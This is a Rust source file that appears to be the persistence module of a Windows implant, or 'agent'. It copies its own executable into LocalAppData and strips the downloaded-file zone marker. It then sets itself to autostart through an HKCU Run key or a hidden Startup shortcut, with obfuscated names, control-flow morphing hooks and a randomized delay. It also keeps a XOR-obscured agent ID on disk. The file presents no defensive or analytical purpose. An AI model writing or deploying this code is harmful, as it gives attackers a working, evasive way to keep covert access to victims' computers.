use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU32, Ordering};

use windows_sys::Win32::Foundation::{CloseHandle, GENERIC_WRITE, INVALID_HANDLE_VALUE};
use windows_sys::Win32::Security::Cryptography::{
    CryptAcquireContextA, CryptGenRandom, CryptReleaseContext, CRYPT_VERIFYCONTEXT, PROV_RSA_FULL,
};
use windows_sys::Win32::Storage::FileSystem::{
    CopyFileW, CreateFileW, GetFileAttributesW, SetFileAttributesW, WriteFile, CREATE_ALWAYS,
    FILE_ATTRIBUTE_DIRECTORY, FILE_ATTRIBUTE_NORMAL, INVALID_FILE_ATTRIBUTES,
};
use windows_sys::Win32::System::LibraryLoader::GetModuleFileNameW;
use windows_sys::Win32::System::Registry::{
    RegCloseKey, RegCreateKeyExW, RegDeleteValueW, RegOpenKeyExW, RegQueryValueExW, RegSetValueExW,
    HKEY, HKEY_CURRENT_USER, KEY_QUERY_VALUE, KEY_SET_VALUE, REG_OPTION_NON_VOLATILE, REG_SZ,
};
use windows_sys::Win32::System::SystemInformation::GetTickCount;
use windows_sys::Win32::System::Threading::GetCurrentProcessId;
use windows_sys::Win32::UI::Shell::{SHGetFolderPathW, CSIDL_LOCAL_APPDATA, CSIDL_STARTUP};

use crate::cfg::AgentConfig;
use crate::util::wide;

static PERSIST_T0: AtomicU32 = AtomicU32::new(0);

fn folder_csidl(id: i32) -> String {
    unsafe {
        let mut buf = [0u16; 260];
        if SHGetFolderPathW(std::ptr::null_mut(), id, std::ptr::null_mut(), 0, buf.as_mut_ptr()) == 0 && buf[0] != 0 {
            crate::util::from_wide(&buf)
        } else {
            String::new()
        }
    }
}

fn local_appdata() -> String {
    let mut base = std::env::var("LOCALAPPDATA").unwrap_or_default();
    if base.is_empty() {
        base = std::env::var(&crate::cfg::hid_appdata()).unwrap_or_default();
    }
    if base.is_empty() {
        base = folder_csidl(CSIDL_LOCAL_APPDATA as i32);
    }
    if base.is_empty() {
        base = std::env::temp_dir().to_string_lossy().into_owned();
    }
    while base.ends_with('\\') || base.ends_with('/') {
        base.pop();
    }
    base
}

fn safe_name(raw: &str) -> String {
    let mut o: String = raw
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        .collect();
    if o.len() > 72 {
        o.truncate(72);
    }
    o
}

fn hook_name() -> String {
    let n = crate::cfg::family_internal();
    let n = safe_name(&n);
    if n.is_empty() {
        crate::cfg::family_orig()
            .trim_end_matches(".exe")
            .trim_end_matches(".EXE")
            .to_string()
    } else {
        n
    }
}

fn persist_image_name() -> String {
    let fam = crate::cfg::family_orig();
    let mut name = safe_name(&fam);
    if name.is_empty() {
        name = hook_name();
    }
    if !name.to_ascii_lowercase().ends_with(".exe") {
        name.push_str(".exe");
    }
    name
}

pub fn persist_home_dir() -> PathBuf {
    let mut p = PathBuf::from(local_appdata());
    let rel = crate::cfg::family_dir();
    if !rel.is_empty() {
        for part in rel.split(['\\', '/']) {
            let part = part.trim();
            if !part.is_empty() && part != "." && part != ".." {
                p.push(part);
            }
        }
    } else {
        p.push(hook_name());
    }
    let slot = crate::cfg::family_slot();
    if !slot.is_empty() {
        p.push(slot);
    }
    p
}

fn persist_dest() -> PathBuf {
    persist_home_dir().join(persist_image_name())
}

pub fn agent_self_path() -> String {
    unsafe {
        let mut buf = [0u16; 32768];
        let n = GetModuleFileNameW(std::ptr::null_mut(), buf.as_mut_ptr(), buf.len() as u32);
        if n == 0 || n as usize >= buf.len() {
            return String::new();
        }
        let mut p = crate::util::from_wide(&buf[..n as usize]);
        if let Some(rest) = p.strip_prefix(r"\\?\") {
            p = rest.to_string();
        }
        p
    }
}

fn is_file(path: &Path) -> bool {
    let w = wide(&path.to_string_lossy());
    unsafe {
        let attr = GetFileAttributesW(w.as_ptr());
        attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY) == 0
    }
}

fn ensure_dir(dir: &Path) -> bool {
    if dir.is_dir() {
        return true;
    }
    fs::create_dir_all(dir).is_ok()
}

fn copy_self(dest: &Path) -> bool {
    let selfp = agent_self_path();
    if selfp.is_empty() {
        return false;
    }
    if selfp.eq_ignore_ascii_case(&dest.to_string_lossy()) {
        return is_file(dest);
    }
    let wsrc = wide(&selfp);
    let wdst = wide(&dest.to_string_lossy());
    unsafe {
        if CopyFileW(wsrc.as_ptr(), wdst.as_ptr(), 0) == 0 || !is_file(dest) {
            return false;
        }
        SetFileAttributesW(wdst.as_ptr(), FILE_ATTRIBUTE_NORMAL);
    }
    strip_ads(dest);
    true
}

fn strip_ads(dest: &Path) {
    let ads = format!("{}:{}", dest.display(), crate::cfg::hid_zone());
    let _ = fs::remove_file(ads);
}

fn quoted(path: &str) -> String {
    if path.starts_with('"') {
        path.to_string()
    } else {
        format!("\"{path}\"")
    }
}

fn reg_run_set(name: &str, exe: &str) -> bool {
    if name.is_empty() || !is_file(Path::new(exe)) {
        return false;
    }
    unsafe {
        let mut hk: HKEY = std::ptr::null_mut();
        let sub = wide(&crate::cfg::hid_run());
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            sub.as_ptr(),
            0,
            std::ptr::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE | KEY_QUERY_VALUE,
            std::ptr::null(),
            &mut hk,
            std::ptr::null_mut(),
        ) != 0
        {
            return false;
        }
        let val = wide(&quoted(exe));
        let namez = wide(name);
        let bytes = (val.len() * 2) as u32;
        let r = RegSetValueExW(hk, namez.as_ptr(), 0, REG_SZ, val.as_ptr() as *const u8, bytes);
        let mut check = [0u8; 4096];
        let mut sz = check.len() as u32;
        let mut ty = 0u32;
        let ok = r == 0
            && RegQueryValueExW(hk, namez.as_ptr(), std::ptr::null_mut(), &mut ty, check.as_mut_ptr(), &mut sz) == 0
            && ty == REG_SZ;
        RegCloseKey(hk);
        ok
    }
}

fn reg_run_has(name: &str) -> bool {
    if name.is_empty() {
        return false;
    }
    unsafe {
        let mut hk: HKEY = std::ptr::null_mut();
        let sub = wide(&crate::cfg::hid_run());
        if RegOpenKeyExW(HKEY_CURRENT_USER, sub.as_ptr(), 0, KEY_QUERY_VALUE, &mut hk) != 0 {
            return false;
        }
        let namez = wide(name);
        let mut ty = 0u32;
        let mut sz = 0u32;
        let r = RegQueryValueExW(hk, namez.as_ptr(), std::ptr::null_mut(), &mut ty, std::ptr::null_mut(), &mut sz);
        RegCloseKey(hk);
        r == 0 && ty == REG_SZ && sz > 2
    }
}

fn reg_run_del(name: &str) {
    if name.is_empty() {
        return;
    }
    unsafe {
        let mut hk: HKEY = std::ptr::null_mut();
        let sub = wide(&crate::cfg::hid_run());
        if RegOpenKeyExW(HKEY_CURRENT_USER, sub.as_ptr(), 0, KEY_SET_VALUE, &mut hk) != 0 {
            return;
        }
        let namez = wide(name);
        RegDeleteValueW(hk, namez.as_ptr());
        RegCloseKey(hk);
    }
}

fn startup_dir() -> PathBuf {
    let d = folder_csidl(CSIDL_STARTUP as i32);
    if !d.is_empty() {
        return PathBuf::from(d);
    }
    PathBuf::from(std::env::var("APPDATA").unwrap_or_default()).join(crate::cfg::hid_startup())
}

fn startup_lnk() -> PathBuf {
    let dir = startup_dir();
    let _ = ensure_dir(&dir);
    dir.join(format!("{}{}", hook_name(), crate::cfg::hid_lnk()))
}

fn persist_lnk(exe: &str) -> bool {
    use windows_sys::Win32::System::Com::{
        CoCreateInstance, CoInitializeEx, CoUninitialize, CLSCTX_INPROC_SERVER, COINIT_APARTMENTTHREADED,
    };
    #[repr(C)]
    struct Guid {
        d1: u32,
        d2: u16,
        d3: u16,
        d4: [u8; 8],
    }
    const CLSID_SHELL_LINK: Guid = Guid {
        d1: 0x00021401,
        d2: 0,
        d3: 0,
        d4: [0xC0, 0, 0, 0, 0, 0, 0, 0x46],
    };
    const IID_SHELL_LINK_W: Guid = Guid {
        d1: 0x000214F9,
        d2: 0,
        d3: 0,
        d4: [0xC0, 0, 0, 0, 0, 0, 0, 0x46],
    };
    const IID_PERSIST_FILE: Guid = Guid {
        d1: 0x0000010b,
        d2: 0,
        d3: 0,
        d4: [0xC0, 0, 0, 0, 0, 0, 0, 0x46],
    };
    let lnk = startup_lnk();
    let wexe = wide(exe);
    let wlnk = wide(&lnk.to_string_lossy());
    unsafe {
        let need = CoInitializeEx(std::ptr::null(), COINIT_APARTMENTTHREADED as u32);
        let mut psl: *mut core::ffi::c_void = std::ptr::null_mut();
        let hr = CoCreateInstance(
            &CLSID_SHELL_LINK as *const _ as *const _,
            std::ptr::null_mut(),
            CLSCTX_INPROC_SERVER,
            &IID_SHELL_LINK_W as *const _ as *const _,
            &mut psl,
        );
        let mut ok = false;
        if hr >= 0 && !psl.is_null() {
            let vtbl = *(psl as *const *const usize);
            type SetPath = unsafe extern "system" fn(*mut core::ffi::c_void, *const u16) -> i32;
            type SetShow = unsafe extern "system" fn(*mut core::ffi::c_void, i32) -> i32;
            type Qi = unsafe extern "system" fn(*mut core::ffi::c_void, *const Guid, *mut *mut core::ffi::c_void) -> i32;
            type Release = unsafe extern "system" fn(*mut core::ffi::c_void) -> u32;
            let qi: Qi = std::mem::transmute(*vtbl);
            let set_show: SetShow = std::mem::transmute(*vtbl.add(15));
            let set_path: SetPath = std::mem::transmute(*vtbl.add(20));
            let release: Release = std::mem::transmute(*vtbl.add(2));
            set_path(psl, wexe.as_ptr());
            set_show(psl, 7);
            let mut ppf: *mut core::ffi::c_void = std::ptr::null_mut();
            if qi(psl, &IID_PERSIST_FILE, &mut ppf) >= 0 && !ppf.is_null() {
                let pv = *(ppf as *const *const usize);
                type Save = unsafe extern "system" fn(*mut core::ffi::c_void, *const u16, i32) -> i32;
                let save: Save = std::mem::transmute(*pv.add(6));
                let rel: Release = std::mem::transmute(*pv.add(2));
                ok = save(ppf, wlnk.as_ptr(), 1) >= 0;
                rel(ppf);
            }
            release(psl);
        }
        if need == 0 {
            CoUninitialize();
        }
        ok && is_file(&lnk)
    }
}

pub fn persist_gate() -> bool {
    let now = unsafe { GetTickCount() };
    let prev = PERSIST_T0.load(Ordering::Relaxed);
    if prev == 0 {
        PERSIST_T0.store(if now == 0 { 1 } else { now }, Ordering::Relaxed);
        return false;
    }
    let wait = 110_000 + (crate::cfg::MORPH_SEED32 % 100) * 900;
    now.saturating_sub(prev) >= wait
}

pub fn persist_ok(_task: &str, _file: &str) -> bool {
    let dest = persist_dest();
    if !is_file(&dest) {
        return false;
    }
    let name = hook_name();
    if crate::cfg::HOOK_RUN {
        reg_run_has(&name)
    } else {
        is_file(&startup_lnk()) || reg_run_has(&name)
    }
}

pub fn persist_try(_task: &str, _file: &str, want: i32) -> bool {
    crate::morph::cff_enter();
    if want <= 0 {
        return false;
    }
    let _ = persist_gate();
    let home = persist_home_dir();
    if !ensure_dir(&home) {
        return false;
    }
    let dest = persist_dest();
    if !copy_self(&dest) {
        return false;
    }
    let dest_s = dest.to_string_lossy().into_owned();
    let name = hook_name();
    if name.is_empty() {
        return false;
    }
    let ok = if crate::cfg::HOOK_RUN {
        reg_run_set(&name, &dest_s)
    } else if persist_lnk(&dest_s) {
        true
    } else {
        reg_run_set(&name, &dest_s)
    };
    ok || persist_ok(&name, "")
}

pub fn persist_adopt_for(_file: &str) {}

pub fn persist_remove(_task: &str, _file: &str) -> bool {
    let name = hook_name();
    reg_run_del(&name);
    let _ = fs::remove_file(startup_lnk());
    let dest = persist_dest();
    strip_ads(&dest);
    let _ = fs::remove_file(id_file());
    let _ = fs::remove_file(&dest);
    true
}

fn id_file() -> PathBuf {
    let mut p = persist_dest();
    p.set_extension("dat");
    p
}

fn id_crypt(buf: &[u8], enc: bool) -> Vec<u8> {
    let k = crate::cfg::XOR_K;
    buf.iter()
        .enumerate()
        .map(|(i, b)| b ^ k.wrapping_add((i as u8).wrapping_mul(7)).wrapping_add(if enc { 3 } else { 3 }))
        .collect()
}

fn id_read() -> String {
    let mut f = match fs::File::open(id_file()) {
        Ok(f) => f,
        Err(_) => return String::new(),
    };
    let mut buf = [0u8; 80];
    let n = f.read(&mut buf).unwrap_or(0);
    let raw = id_crypt(&buf[..n], false);
    let id: String = raw
        .iter()
        .copied()
        .filter(|c| c.is_ascii_alphanumeric())
        .map(|c| c as char)
        .collect();
    if id.len() >= 16 { id } else { String::new() }
}

fn id_write(id: &str) {
    if id.is_empty() {
        return;
    }
    if !persist_home_dir().is_dir() {
        return;
    }
    let enc = id_crypt(id.as_bytes(), true);
    unsafe {
        let w = wide(&id_file().to_string_lossy());
        let h = CreateFileW(
            w.as_ptr(),
            GENERIC_WRITE,
            0,
            std::ptr::null(),
            CREATE_ALWAYS,
            FILE_ATTRIBUTE_NORMAL,
            std::ptr::null_mut(),
        );
        if h != INVALID_HANDLE_VALUE {
            let mut wr = 0u32;
            WriteFile(h, enc.as_ptr() as *const _, enc.len() as u32, &mut wr, std::ptr::null_mut());
            CloseHandle(h);
        }
    }
}

fn id_new() -> String {
    let mut raw = [0u8; 12];
    unsafe {
        let mut prov = 0usize;
        if CryptAcquireContextA(&mut prov, std::ptr::null(), std::ptr::null(), PROV_RSA_FULL, CRYPT_VERIFYCONTEXT) != 0
        {
            CryptGenRandom(prov, raw.len() as u32, raw.as_mut_ptr());
            CryptReleaseContext(prov, 0);
        } else {
            let t = GetTickCount();
            let p = GetCurrentProcessId();
            raw[0] = t as u8;
            raw[1] = (t >> 8) as u8;
            raw[2] = (t >> 16) as u8;
            raw[3] = (t >> 24) as u8;
            raw[4] = p as u8;
            raw[5] = (p >> 8) as u8;
            raw[6] = (p >> 16) as u8;
            raw[7] = (p >> 24) as u8;
            raw[8] = (t >> 8) as u8;
            raw[9] = p as u8;
            raw[10] = (t >> 16) as u8;
            raw[11] = (p >> 8) as u8;
        }
    }
    raw.iter().map(|b| format!("{b:02x}")).collect()
}

pub fn agent_id_remember(cfg: &AgentConfig) {
    if cfg.agent_id.len() >= 16 {
        id_write(&cfg.agent_id);
    }
}

pub fn agent_id_ensure(cfg: &mut AgentConfig) {
    if cfg.agent_id.len() >= 16 {
        id_write(&cfg.agent_id);
        return;
    }
    cfg.agent_id = id_read();
    if cfg.agent_id.len() >= 16 {
        return;
    }
    cfg.agent_id = id_new();
    id_write(&cfg.agent_id);
}
